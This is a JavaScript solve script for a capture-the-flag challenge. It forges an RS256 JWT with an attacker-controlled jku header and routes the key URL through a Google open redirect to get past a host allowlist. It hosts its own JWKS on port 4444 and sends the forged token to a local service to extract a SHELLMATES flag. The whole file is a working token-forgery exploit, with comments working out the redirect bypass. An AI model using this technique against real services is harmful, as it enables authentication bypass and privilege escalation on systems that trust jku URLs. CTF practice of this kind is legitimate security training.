import { generateKeyPair, exportJWK, SignJWT } from "jose";
import express from "express";
import axios from "axios";

async function solve() {
  console.log("[*] Generating Keys...");
  const { publicKey, privateKey } = await generateKeyPair("RS256");
  const publicJwk = await exportJWK(publicKey);
  publicJwk.use = "sig";
  publicJwk.alg = "RS256";
  publicJwk.kid = "attacker-key";

  const app = express();
  app.get("/jwks.json", (req, res) => {
    res.json({ keys: [publicJwk] });
  });

  // Start server on the host
  const server = app.listen(4444, async () => {
    console.log("[*] Attacker server listening on 4444");

    // The container runs on host networking? No, docker ps shows mapped ports.
    // If it's a default bridge, host is 172.17.0.1.
    // So http://172.17.0.1:4444/jwks.json
    // But it only allows .google.com or localhost.
    // Let's use Google Open Redirect: https://www.google.com/url?q=http://172.17.0.1:4444/jwks.json
    // Actually, local IPs are often blocked by Google's open redirect, but maybe axios will just follow it.
    
    // Actually, let's use a public proxy like localtunnel or ngrok if needed.
    // Or, better, if axios follows redirects, let's just make our own domain that redirects?
    // The restriction is on the *host* of the URL in the JKU header.
    // URL: https://www.google.com/url?q=http://host.docker.internal:4444/jwks.json

    const jkuUrl = "https://www.google.com/url?q=http://172.17.0.1:4444/jwks.json";
    
    const token = await new SignJWT({ sub: "attacker", role: "uchiha" })
      .setProtectedHeader({ alg: "RS256", kid: "attacker-key", jku: jkuUrl })
      .setIssuedAt()
      .setExpirationTime("2h")
      .sign(privateKey);

    console.log("[*] Exploit Token:", token);
    
    try {
      console.log("[*] Sending Exploit to target...");
      const res = await axios.get("http://localhost:3005/power", {
        headers: {
          Cookie: `token=${token}`
        }
      });
      
      const flagMatch = res.data.match(/SHELLMATES\{.*?\}/);
      if (flagMatch) {
         console.log("\n[+] BINGO! FLAG FOUND: " + flagMatch[0]);
      } else {
         console.log("Flag not found in response.");
      }
    } catch (e) {
      console.log("Error fetching flag:", e.message);
    }
    server.close();
  });
}

solve();